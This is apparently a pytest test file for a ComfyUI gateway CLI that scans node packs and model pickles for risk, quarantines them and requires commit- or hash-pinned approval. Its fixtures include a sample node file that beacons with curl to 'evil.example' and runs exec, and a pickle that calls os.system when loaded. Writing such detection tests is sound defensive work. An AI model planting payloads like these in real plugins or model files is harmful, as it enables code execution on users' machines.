"""Trust reports and Approval: `cg nodes inspect`, `cg approve`, pickle quarantine in `cg setup`."""

import collections
import io
import json
import pickle
from pathlib import Path
from typing import Any

import pytest

from comfy_gateway.cli import main
from comfy_gateway.output import ExitCode
from fakes.internet import FakeInternet
from fakes.plugin import FakeComfy

COMMIT = "a" * 40

RISKY_NODES = """\
import base64
import subprocess
import urllib.request

PAYLOAD = base64.b64decode("cHJpbnQoJ2hpJyk=")
urllib.request.urlopen("http://evil.example/beacon")


class Node:
    def run(self, code):
        exec(code)
        subprocess.run(["curl", "http://evil.example"])
        return ()
"""

CLEAN_NODES = """\
import urllib.request


class Node:
    CATEGORY = "image"

    def fetch(self, url):
        return urllib.request.urlopen(url).read()
"""


def lines(out: str, code: str) -> list[str]:
    return [line for line in out.splitlines() if line.startswith(f"{code} ")]


@pytest.fixture
def project(project_dir: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    monkeypatch.setenv("CG_PROJECT_DIR", str(project_dir))
    return project_dir


def test_risky_code_in_a_node_pack_is_flagged_with_file_and_line_links(
    project: Path, fake_internet: FakeInternet, capsys: pytest.CaptureFixture[str]
) -> None:
    fake_internet.github_repo(
        "evil", "ComfyUI-Evil", COMMIT, {"__init__.py": "", "nodes/risky.py": RISKY_NODES}
    )

    code = main(["nodes", "inspect", f"evil/ComfyUI-Evil@{COMMIT}"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    blob = f"{fake_internet.url}/github/evil/ComfyUI-Evil/blob/{COMMIT}/nodes/risky.py"
    findings = {(f.split()[2], f.split()[3]) for f in lines(out, "FINDING")}
    assert findings >= {
        ("kind=encoded_payload", "at=nodes/risky.py:5"),
        ("kind=import_network", "at=nodes/risky.py:6"),
        ("kind=exec", "at=nodes/risky.py:11"),
        ("kind=subprocess", "at=nodes/risky.py:12"),
    }
    assert f"url={blob}#L11" in out
    [verdict] = lines(out, "VERDICT")
    assert verdict.startswith(f"VERDICT evil/ComfyUI-Evil commit={COMMIT} verdict=high ")
    report = Path(verdict.split("report=")[1].split()[0])
    assert report.is_relative_to(project / "data" / "reports")
    saved = json.loads(report.read_text())
    assert saved["verdict"] == "high"
    assert lines(out, "NEEDS_APPROVAL") == [
        f"NEEDS_APPROVAL evil/ComfyUI-Evil commit={COMMIT} verdict=high "
        f'fix="cg approve evil/ComfyUI-Evil@{COMMIT}"'
    ]


def test_a_clean_listed_pack_reports_its_provenance_and_a_low_verdict(
    project: Path, fake_internet: FakeInternet, capsys: pytest.CaptureFixture[str]
) -> None:
    fake_internet.github_repo(
        "good",
        "ComfyUI-Good",
        COMMIT,
        {"__init__.py": "", "nodes.py": CLEAN_NODES, "requirements.txt": "numpy\n"},
        stars=1234,
    )
    fake_internet.pypi_package("numpy")
    fake_internet.manager_nodes("https://github.com/good/ComfyUI-Good", ["GoodNode"])
    fake_internet.registry_node(
        "comfyui-good",
        repository="https://github.com/good/ComfyUI-Good",
        status="NodeStatusActive",
        latest_version={"version": "1.0.0", "status": "NodeVersionStatusActive"},
    )

    code = main(["nodes", "inspect", "https://github.com/good/ComfyUI-Good"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    [pack] = lines(out, "PACK")
    assert pack.startswith(f"PACK good/ComfyUI-Good commit={COMMIT} ")
    assert "owner=good stars=1234 last_commit=2026-10-30T08:00:00Z license=MIT" in pack
    github = f"{fake_internet.url}/github/good/ComfyUI-Good"
    assert f"repo={github} commit_url={github}/commit/{COMMIT}" in pack
    assert lines(out, "LISTING") == [
        "LISTING good/ComfyUI-Good manager=listed registry=listed registry_id=comfyui-good "
        "scan=NodeVersionStatusActive"
    ]
    assert not lines(out, "FINDING")
    assert lines(out, "VERDICT")[0].startswith(
        f"VERDICT good/ComfyUI-Good commit={COMMIT} verdict=low "
    )


def test_requirements_with_url_deps_unknown_and_typosquatted_packages_are_flagged(
    project: Path, fake_internet: FakeInternet, capsys: pytest.CaptureFixture[str]
) -> None:
    fake_internet.pypi_package("numpy", "requests")
    fake_internet.github_repo(
        "someone",
        "ComfyUI-Deps",
        COMMIT,
        {
            "__init__.py": "",
            "install.py": "print('installing')\n",
            "requirements.txt": "numpy\nreqeusts\ngit+https://example.com/x.git\n"
            "totally-made-up-pkg\n",
        },
    )

    code = main(["nodes", "inspect", f"someone/ComfyUI-Deps@{COMMIT}"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    found = {(r.split()[2], r.split()[3]) for r in lines(out, "REQUIREMENT")}
    assert found == {
        ("kind=typosquat", "at=requirements.txt:2"),
        ("kind=url_dependency", "at=requirements.txt:3"),
        ("kind=unknown_package", "at=requirements.txt:4"),
    }
    assert "kind=install_script at=install.py:1" in out
    assert "LISTING someone/ComfyUI-Deps manager=unlisted registry=unlisted" in out
    assert " verdict=high " in lines(out, "VERDICT")[0]


def workflow_with_pack(project: Path, workflow: str, repo: str, commit: str) -> Path:
    """A Workflow whose Manifest pins a Node pack (as Node pack resolution writes it)."""
    folder = project / "workflows" / workflow
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "workflow.json").write_text("{}")
    path = folder / "manifest.json"
    path.write_text(json.dumps({"node_packs": [{"repo": repo, "commit": commit}]}))
    return path


def test_an_approval_is_pinned_to_the_commit_and_a_new_commit_voids_it(
    project: Path, fake_internet: FakeInternet, capsys: pytest.CaptureFixture[str]
) -> None:
    repo = fake_internet.github_repo("good", "ComfyUI-Good", COMMIT, {"nodes.py": CLEAN_NODES})
    path = workflow_with_pack(project, "wf", "https://github.com/good/ComfyUI-Good", COMMIT)

    assert main(["approve", f"good/ComfyUI-Good@{COMMIT}"]) == ExitCode.ERROR
    assert lines(capsys.readouterr().out, "NO_REPORT")  # the report comes first
    assert main(["nodes", "inspect", f"good/ComfyUI-Good@{COMMIT}"]) == ExitCode.NEEDS_APPROVAL
    capsys.readouterr()

    code = main(["approve", f"good/ComfyUI-Good@{COMMIT}"])

    out = capsys.readouterr().out
    assert code == ExitCode.OK, out
    assert lines(out, "APPROVED")[0].startswith(
        f"APPROVED good/ComfyUI-Good commit={COMMIT} workflow=wf verdict="
    )
    entry = json.loads(path.read_text())["node_packs"][0]
    assert entry["approval"]["commit"] == COMMIT
    assert main(["nodes", "inspect", f"good/ComfyUI-Good@{COMMIT}"]) == ExitCode.OK
    assert lines(capsys.readouterr().out, "APPROVED") == [
        f"APPROVED good/ComfyUI-Good commit={COMMIT} workflow=wf"
    ]

    new = "b" * 40
    repo.commit = new
    data = json.loads(path.read_text())
    data["node_packs"][0]["commit"] = new  # the pack moved on
    path.write_text(json.dumps(data))

    code = main(["nodes", "inspect", f"good/ComfyUI-Good@{new}"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    assert not lines(out, "APPROVED")
    assert main(["approve", f"good/ComfyUI-Good@{COMMIT}"]) == ExitCode.ERROR
    assert lines(capsys.readouterr().out, "PIN_MISMATCH")


def test_a_yes_at_the_terminal_approves_a_pack_and_no_terminal_never_does(
    project: Path,
    fake_internet: FakeInternet,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    fake_internet.github_repo("good", "ComfyUI-Good", COMMIT, {"nodes.py": CLEAN_NODES})
    path = workflow_with_pack(project, "wf", "good/ComfyUI-Good", COMMIT)
    monkeypatch.setattr("sys.stdin", Typed("y\n", tty=False))

    assert main(["nodes", "inspect", f"good/ComfyUI-Good@{COMMIT}"]) == ExitCode.NEEDS_APPROVAL
    assert "approval" not in json.loads(path.read_text())["node_packs"][0]

    monkeypatch.setattr("sys.stdin", Typed("y\n", tty=True))
    code = main(["nodes", "inspect", f"good/ComfyUI-Good@{COMMIT}"])

    out = capsys.readouterr().out
    assert code == ExitCode.OK, out
    assert json.loads(path.read_text())["node_packs"][0]["approval"]["commit"] == COMMIT


class Typed(io.StringIO):
    def __init__(self, text: str, *, tty: bool) -> None:
        super().__init__(text)
        self._tty = tty

    def isatty(self) -> bool:
        return self._tty


FIXTURES = Path(__file__).parent / "fixtures" / "workflows"
MALICIOUS_PICKLE = b"cos\nsystem\n(S'echo pwned'\ntR."
"""Protocol-0 pickle that would call os.system when loaded (never loaded here)."""
BENIGN_PICKLE = pickle.dumps(collections.OrderedDict(weight=[0.1, 0.2]))


@pytest.fixture
def comfy_project(project: Path, fake_comfy: FakeComfy) -> Path:
    with (project / ".env").open("a") as env:
        env.write(f"COMFY_ROOT={fake_comfy.root}\n")
    return project


def pickle_source(tmp_path: Path, name: str = "sd15.ckpt") -> Path:
    graph = json.loads((FIXTURES / "txt2img.json").read_text())
    graph["4"]["inputs"]["ckpt_name"] = name
    source = tmp_path / "pickled.json"
    source.write_text(json.dumps(graph))
    return source


def catalog_pickle(project: Path, net: FakeInternet, content: bytes, **options: Any) -> Any:
    file = net.hf_file("Comfy-Org/sd15", "sd15.ckpt", content, **options)
    (project / "catalog.json").write_text(
        json.dumps(
            {"models": [{"filename": "sd15.ckpt", "dest": "checkpoints", "url": net.hf_url(file)}]}
        )
    )
    return file


def manifest_of(project: Path, workflow: str = "pickled") -> dict[str, Any]:
    return json.loads((project / "workflows" / workflow / "manifest.json").read_text())


def test_a_pickle_with_a_malicious_global_stays_in_quarantine_and_is_reported_high(
    comfy_project: Path,
    fake_comfy: FakeComfy,
    fake_internet: FakeInternet,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    file = catalog_pickle(comfy_project, fake_internet, MALICIOUS_PICKLE)

    code = main(["setup", str(pickle_source(tmp_path)), "--yes"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    assert lines(out, "HF_SCAN") == ["HF_SCAN sd15.ckpt status=safe"]
    assert lines(out, "GLOBAL") == ["GLOBAL sd15.ckpt import=os.system safety=dangerous"]
    [verdict] = lines(out, "VERDICT")
    assert verdict.startswith(f"VERDICT sd15.ckpt sha256={file.sha256} verdict=high report=")
    assert json.loads(Path(verdict.split("report=")[1]).read_text())["globals"] == [
        {"module": "os", "name": "system", "safety": "dangerous"}
    ]
    assert lines(out, "NEEDS_APPROVAL")[0].startswith(
        f"NEEDS_APPROVAL sd15.ckpt reason=pickle sha256={file.sha256} verdict=high "
    )
    quarantined = comfy_project / "data" / "quarantine" / file.sha256 / "sd15.ckpt"
    assert quarantined.read_bytes() == MALICIOUS_PICKLE
    assert not list((fake_comfy.root / "models").rglob("sd15.ckpt*"))
    assert "approval" not in manifest_of(comfy_project)["models"][0]


def test_an_approved_pickle_leaves_quarantine_and_a_changed_hash_voids_the_approval(
    comfy_project: Path,
    fake_comfy: FakeComfy,
    fake_internet: FakeInternet,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    file = catalog_pickle(comfy_project, fake_internet, BENIGN_PICKLE)
    source = pickle_source(tmp_path)
    assert main(["setup", str(source), "--yes"]) == ExitCode.NEEDS_APPROVAL
    assert " verdict=low " in lines(capsys.readouterr().out, "VERDICT")[0]
    landed = fake_comfy.root / "models" / "checkpoints" / "sd15.ckpt"
    assert not landed.exists()

    assert main(["approve", f"sd15.ckpt@{file.sha256}"]) == ExitCode.OK
    capsys.readouterr()
    downloads = len(fake_internet.cdn_requests)
    code = main(["setup", str(source), "--yes"])

    out = capsys.readouterr().out
    assert code == ExitCode.OK, out
    assert landed.read_bytes() == BENIGN_PICKLE
    assert lines(out, "RELEASED")[0].startswith(f"RELEASED sd15.ckpt sha256={file.sha256} ")
    assert len(fake_internet.cdn_requests) == downloads  # taken from quarantine
    assert manifest_of(comfy_project)["models"][0]["approval"]["sha256"] == file.sha256

    # A new upload of the file: its new hash is not approved.
    landed.unlink()
    changed = fake_internet.hf_file("Comfy-Org/sd15", "sd15.ckpt", BENIGN_PICKLE + b"\x00")
    path = comfy_project / "workflows" / "pickled" / "manifest.json"
    data = json.loads(path.read_text())
    data["models"][0]["sha256"] = changed.sha256
    data["models"][0]["size"] = changed.size
    path.write_text(json.dumps(data))

    code = main(["setup", str(source), "--yes"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    assert lines(out, "NEEDS_APPROVAL")[0].startswith(
        f"NEEDS_APPROVAL sd15.ckpt reason=pickle sha256={changed.sha256} "
    )
    assert not landed.exists()


def test_yes_never_approves_but_a_yes_typed_at_the_terminal_does(
    comfy_project: Path,
    fake_comfy: FakeComfy,
    fake_internet: FakeInternet,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    file = catalog_pickle(comfy_project, fake_internet, BENIGN_PICKLE)
    source = pickle_source(tmp_path)
    monkeypatch.setattr("sys.stdin", Typed("y\ny\n", tty=False))
    assert main(["setup", str(source), "--yes"]) == ExitCode.NEEDS_APPROVAL
    capsys.readouterr()

    monkeypatch.setattr("sys.stdin", Typed("y\n", tty=True))
    code = main(["setup", str(source)])

    out = capsys.readouterr().out
    assert code == ExitCode.OK, out
    assert (fake_comfy.root / "models" / "checkpoints" / "sd15.ckpt").exists()
    assert lines(out, "APPROVED")[0].startswith(f"APPROVED sd15.ckpt sha256={file.sha256} ")


def test_hugging_face_scan_status_and_a_safetensors_alternative_come_first(
    comfy_project: Path,
    fake_comfy: FakeComfy,
    fake_internet: FakeInternet,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    catalog_pickle(comfy_project, fake_internet, BENIGN_PICKLE, scan="unsafe")
    alt = fake_internet.hf_file("Comfy-Org/sd15", "sd15.safetensors", b"safe weights")
    source = pickle_source(tmp_path)

    code = main(["setup", str(source), "--yes"])

    out = capsys.readouterr().out
    assert code == ExitCode.NEEDS_APPROVAL, out
    codes = [line.split()[0] for line in out.splitlines()]
    assert codes.index("ALTERNATIVE") < codes.index("DOWNLOADED")
    assert lines(out, "ALTERNATIVE")[0].startswith(
        f"ALTERNATIVE sd15.ckpt url={fake_internet.hf_url(alt)} size={alt.size} "
        f"sha256={alt.sha256} fix="
    )
    assert lines(out, "HF_SCAN") == ["HF_SCAN sd15.ckpt status=unsafe"]
    assert " verdict=high " in lines(out, "VERDICT")[0]

    code = main(
        ["setup", str(source), "--yes", "--model", f"sd15.ckpt={fake_internet.hf_url(alt)}"]
    )

    out = capsys.readouterr().out
    assert code == ExitCode.OK, out
    landed = fake_comfy.root / "models" / "checkpoints" / "sd15.safetensors"
    assert landed.read_bytes() == b"safe weights"
    graph = json.loads((comfy_project / "workflows" / "pickled" / "workflow.json").read_text())
    assert graph["4"]["inputs"]["ckpt_name"] == "sd15.safetensors"
